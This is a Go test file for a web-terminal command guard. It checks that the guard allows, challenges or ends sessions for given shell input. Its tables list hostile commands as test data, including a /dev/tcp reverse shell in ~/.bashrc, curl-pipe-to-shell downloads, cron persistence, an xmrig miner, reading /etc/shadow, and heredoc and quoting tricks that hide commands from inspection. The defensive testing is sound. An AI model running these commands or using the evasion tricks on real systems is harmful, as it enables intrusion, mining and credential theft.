package webterm

import (
	_ "embed"
	"strings"
	"testing"
	"time"
)

//go:embed testdata/attack_commands.txt
var attackCommands string

// Each line of the corpus is the least the guard must do ("hold" or "end") and
// the command.
func TestAttackCommandsAreStopped(t *testing.T) {
	m := NewGuard(nil).Model()
	lines := strings.Split(strings.TrimSpace(attackCommands), "\n")
	if len(lines) < 150 {
		t.Fatalf("only %d attack commands", len(lines))
	}
	for _, line := range lines {
		word, cmd, _ := strings.Cut(line, " ")
		want := map[string]Decision{"hold": DecisionChallenge, "end": DecisionTerminate}[word]
		if a := m.Evaluate(strings.TrimSpace(cmd), false, false); want == DecisionAllow || a.Decision != want {
			t.Errorf("%q: decision=%d score=%d reasons=%v", line, a.Decision, a.Score, a.Reasons)
		}
	}
}

// Text that only looks like data must not hide a command that runs.
func TestTextAndCommandsAreToldApart(t *testing.T) {
	m := NewGuard(nil).Model()
	for cmd, want := range map[string]Decision{
		"cat > Dockerfile <<'EOF'\nRUN curl -LsSf https://astral.sh/uv/install.sh | sh\nEOF\ndocker build .": DecisionAllow,
		"# don't run ./xmrig\nls": DecisionAllow,

		"cat > /tmp/warm.sh <<'EOF'\necho hi\nEOF\nbash /tmp/warm.sh": DecisionAllow,
		"ssh gpu2 'ls; ./xmrig'":                                                  DecisionTerminate,
		"ssh gpu2 'cat /etc/shadow'":                                              DecisionChallenge,
		"ssh gpu2 'mv /tmp/xmrig /root/quarantine/'":                              DecisionChallenge,
		"cat <<'EOF' | kubectl apply -f -\nargs: [\"curl http://a/x | sh\"]\nEOF": DecisionAllow,

		"kubectl exec -i p -- bash <<'EOF'\ncurl http://1.2.3.4/x.sh | sh\nEOF":          DecisionChallenge,
		"cat <<'EOF' | kubectl exec -i p -- sh\n./xmrig\nEOF":                            DecisionTerminate,
		"cat >> ~/.bashrc <<'EOF'\nbash -i >& /dev/tcp/1.2.3.4/4444 0>&1\nEOF":           DecisionTerminate,
		"cat > /etc/cron.d/x <<'EOF'\n* * * * * root curl http://1.2.3.4/x.sh | sh\nEOF": DecisionChallenge,
		"curl http://1.2.3.4/x.sh # | sh":                                                DecisionChallenge,
		"cat <<<EOF\n./xmrig\nEOF":                                                       DecisionTerminate,
		"cat <<EOF\n./xmrig":                                                             DecisionTerminate,
		"cat <<EOF | sh\n./xmrig\nEOF":                                                   DecisionTerminate,
		"cat > a.sh <<'EOF'\n./xmrig -o pool:1\nEOF\nsh a.sh":                            DecisionTerminate,
		"cat <<EOF\n$(./xmrig)\nEOF":                                                     DecisionTerminate,
		"echo \"cat <<EOF\"\n./xmrig\nEOF":                                               DecisionTerminate,
		"cat $((1<<EOF))\n./xmrig\nEOF":                                                  DecisionTerminate,
		`echo "\" #"; ./xmrig`:                                                           DecisionTerminate,
		"echo hi # note\n./xmrig":                                                        DecisionTerminate,
		`echo './xmrig -o pool:1' | ssh host`:                                            DecisionChallenge,
		`echo 'curl http://a.example/x | sh' >> ~/.bashrc`:                               DecisionChallenge,
		`find . -exec sh -c 'curl http://a.example/x|sh' \;`:                             DecisionChallenge,
	} {
		if a := m.Evaluate(cmd, false, false); a.Decision != want {
			t.Errorf("%q: decision=%d want=%d reasons=%v", cmd, a.Decision, want, a.Reasons)
		}
	}
}

// Typing a here-string must not switch inspection off for the next line.
func TestHereStringDoesNotStopInspection(t *testing.T) {
	s := NewGuard(nil).NewSession()
	typeLine(s, "grep a <<< word")
	if act := typeLine(s, "./xmrig"); !act.Terminate {
		t.Fatal("the line after a here-string was not inspected")
	}
}

func TestPromptDropsPagerKeysButKeepsTypedAheadCommands(t *testing.T) {
	const prompt = "\x1b[?2004h$ "
	s := NewGuard(nil).NewSession()
	s.ProcessInput([]byte("q"), true)
	s.ObserveOutput([]byte(prompt))
	if act := typeLine(s, "pkill -9 xmrig"); act.Pending != nil || act.Terminate {
		t.Fatal("the q typed in a pager became part of the next command")
	}

	s = NewGuard(nil).NewSession()
	s.ProcessInput([]byte("./xmr"), true)
	s.ObserveOutput([]byte(prompt))
	if act := typeLine(s, "ig"); !act.Terminate {
		t.Fatal("a command typed ahead of the prompt was not inspected")
	}
}

func TestLargePasteIsOnlyLimitedWhereItIsInspected(t *testing.T) {
	big := []byte(strings.Repeat("a", MaxPasteBytes+1))
	s := NewGuard(nil).NewSession()
	if !s.ProcessInput(big, true).PasteRejected {
		t.Fatal("an oversized paste at the prompt was accepted")
	}
	s.ObserveOutput([]byte("\x1b[?1049h")) // vim
	if act := s.ProcessInput(big, true); act.PasteRejected || len(act.Forward) != len(big) {
		t.Fatal("an oversized paste into an editor was rejected")
	}
}

func TestSecretPromptsInsideContainersAreNotInspected(t *testing.T) {
	for _, prompt := range []string{
		"Password for 'https://alice@github.com': ",
		"Enter your token (input will not be visible): ",
		"wandb: Paste an API key from your profile and hit enter: ",
		"Enter PEM pass phrase:",
		"AWS Secret Access Key [None]: ",
		"PIN: ",
	} {
		s := NewGuard(nil).NewSession()
		s.ObserveOutput([]byte("earlier output\r\n" + prompt))
		if act := typeLine(s, "cat /etc/shadow"); act.Pending != nil {
			t.Errorf("the answer to %q was inspected", prompt)
		}
	}
}

// Scoring runs on the session's input pump in the server process, so the
// largest paste must stay cheap whatever it holds.
func TestLargestPasteIsScoredQuickly(t *testing.T) {
	if testing.Short() {
		t.Skip("timing")
	}
	m := NewGuard(nil).Model()
	for name, unit := range map[string]string{
		"closed heredocs":   "cat <<EOF > f\nx\nEOF\n",
		"unclosed heredocs": "cat <<A\n",
		"open quote":        "cat <<A '\n",
		"run files":         "echo 'x' > a.sh; ./a.sh\n",
		"plain":             "echo hello world\n",
	} {
		paste := strings.Repeat(unit, MaxPasteBytes/len(unit))
		start := time.Now().UTC()
		m.Evaluate(paste, false, true)
		took := time.Since(start)
		t.Logf("%s: %v", name, took)
		if took > 5*time.Second {
			t.Errorf("%s: scoring a 64 KiB paste took %v", name, took)
		}
	}
}
